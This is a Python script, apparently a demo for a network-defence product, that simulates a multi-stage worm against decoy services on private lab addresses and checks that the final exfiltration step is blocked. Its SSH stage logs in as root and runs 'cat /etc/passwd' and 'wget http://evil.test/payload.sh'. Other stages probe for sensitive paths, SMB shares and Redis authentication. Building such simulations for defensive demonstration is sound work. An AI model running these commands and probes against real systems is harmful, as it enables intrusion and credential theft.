"""Autonomous 5-stage worm simulation for live HMG 3.0 namespace demos."""

from __future__ import annotations

import argparse
import asyncio
import os
import sys

import asyncssh
import httpx

DEFAULT_GATEWAY_IP = os.environ.get("HMG_GATEWAY_IP", "10.10.10.1")
DEFAULT_PORTAL_URL = os.environ.get("HMG_PORTAL_URL", "http://10.10.20.50:8080")


def _stage_banner(num: int, title: str) -> None:
    print(f"\n=== Stage {num}: {title} ===", flush=True)


async def stage_baseline(portal_url: str) -> None:
    _stage_banner(1, "Baseline Check")
    url = f"{portal_url.rstrip('/')}/api/heartbeat"
    try:
        async with httpx.AsyncClient(timeout=3.0) as client:
            resp = await client.get(url)
            print(f"[BASELINE] GET {url} -> {resp.status_code} {resp.reason_phrase}")
            print(f"           Body: {resp.text.strip()}")
    except httpx.HTTPError as exc:
        print(f"[BASELINE] Failed reaching {url}: {exc}")


async def stage_http_recon(gateway_ip: str, delay: float) -> None:
    _stage_banner(2, "HTTP Recon")
    base = f"http://{gateway_ip}:8088"
    async with httpx.AsyncClient(timeout=3.0) as client:
        for path in ("/admin", "/.env", "/backup.sql"):
            url = f"{base}{path}"
            try:
                resp = await client.get(
                    url,
                    headers={"User-Agent": "hmg-worm-demo/2.0"},
                )
                print(f"[HTTP] GET {url} -> {resp.status_code}")
            except httpx.HTTPError as exc:
                print(f"[HTTP] GET {url} -> FAILED ({exc})")
            await asyncio.sleep(delay)


async def stage_ssh_lateral(gateway_ip: str, delay: float) -> None:
    _stage_banner(3, "SSH Lateral Movement")
    commands = (
        "whoami",
        "cat /etc/passwd",
        "wget http://evil.test/payload.sh",
    )
    try:
        async with asyncssh.connect(
            gateway_ip,
            port=2222,
            username="root",
            password="synthetic-worm-password",
            known_hosts=None,
            connect_timeout=3.0,
        ) as conn:
            print(f"[SSH] Authenticated to {gateway_ip}:2222 as root (decoy)")
            for cmd in commands:
                res = await conn.run(cmd, check=False)
                first_line = (res.stdout or "").strip().splitlines()[0] if res.stdout else ""
                print(f"[SSH] $ {cmd} -> {first_line}")
                await asyncio.sleep(delay)
    except Exception as exc:
        print(f"[SSH] Connection/session failed on {gateway_ip}:2222 ({exc})")


async def stage_smb_and_redis(gateway_ip: str, delay: float) -> None:
    _stage_banner(4, "SMB & Redis Probes")
    # SMB share probe
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(gateway_ip, 4450),
            timeout=3.0,
        )
        payload = (
            b"\x00\x00\x00\x45\xffSMB\x75\x00\x00\x00\x00"
            + f"\\\\{gateway_ip}\\Billing\x00IPC$\x00".encode("ascii")
        )
        writer.write(payload)
        await writer.drain()
        writer.write_eof()
        await asyncio.wait_for(reader.read(256), timeout=2.0)
        writer.close()
        await writer.wait_closed()
        print(f"[SMB] Sent share probe to {gateway_ip}:4450 (Billing, IPC$)")
    except Exception as exc:
        print(f"[SMB] Probe failed on {gateway_ip}:4450 ({exc})")

    await asyncio.sleep(delay)

    # Redis INFO + AUTH probe
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(gateway_ip, 6379),
            timeout=3.0,
        )
        for cmd in (
            b"*1\r\n$4\r\nINFO\r\n",
            b"*2\r\n$4\r\nAUTH\r\n$20\r\nsynthetic-redis-pass\r\n",
        ):
            writer.write(cmd)
            await writer.drain()
            reply = await asyncio.wait_for(reader.read(512), timeout=2.0)
            preview = reply.decode("utf-8", errors="replace").splitlines()[0] if reply else ""
            label = "INFO" if b"INFO" in cmd else "AUTH <redacted>"
            print(f"[REDIS] {label} -> {preview}")
            await asyncio.sleep(delay)
        writer.close()
        await writer.wait_closed()
    except Exception as exc:
        print(f"[REDIS] Probe failed on {gateway_ip}:6379 ({exc})")


async def stage_exfiltration_blocked(portal_url: str) -> None:
    _stage_banner(5, "Exfiltration Attempt")
    url = f"{portal_url.rstrip('/')}/api/heartbeat"
    try:
        async with httpx.AsyncClient(timeout=3.0) as client:
            resp = await client.get(url)
            print(
                f"[EXFIL] WARNING: {url} still reachable -> {resp.status_code}"
            )
    except (httpx.TimeoutException, httpx.ConnectError, httpx.HTTPError) as exc:
        print(f"[BLOCKED BY HMG NFTABLES] Cannot reach {url} ({type(exc).__name__})")


async def run_worm(gateway_ip: str, portal_url: str, delay: float) -> None:
    print(
        f"Starting autonomous worm simulation (gateway={gateway_ip}, "
        f"portal={portal_url}, delay={delay}s)",
        flush=True,
    )
    await stage_baseline(portal_url)
    await asyncio.sleep(delay)
    await stage_http_recon(gateway_ip, delay)
    await stage_ssh_lateral(gateway_ip, delay)
    await stage_smb_and_redis(gateway_ip, delay)
    await asyncio.sleep(delay)
    await stage_exfiltration_blocked(portal_url)
    print("\nWorm simulation complete.", flush=True)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="HMG 3.0 multi-stage worm attack simulator"
    )
    parser.add_argument(
        "--fast",
        action="store_true",
        help="Use 0.2s delays instead of 1.5s delays for quick testing",
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY_IP,
        help="HMG LAN gateway IP hosting decoys (default: 10.10.10.1)",
    )
    parser.add_argument(
        "--portal",
        default=DEFAULT_PORTAL_URL,
        help="Protected portal base URL (default: http://10.10.20.50:8080)",
    )
    args = parser.parse_args(argv)
    delay = 0.2 if args.fast else 1.5
    try:
        asyncio.run(run_worm(args.gateway, args.portal, delay))
    except KeyboardInterrupt:
        print("\nInterrupted.", file=sys.stderr)
        return 130
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
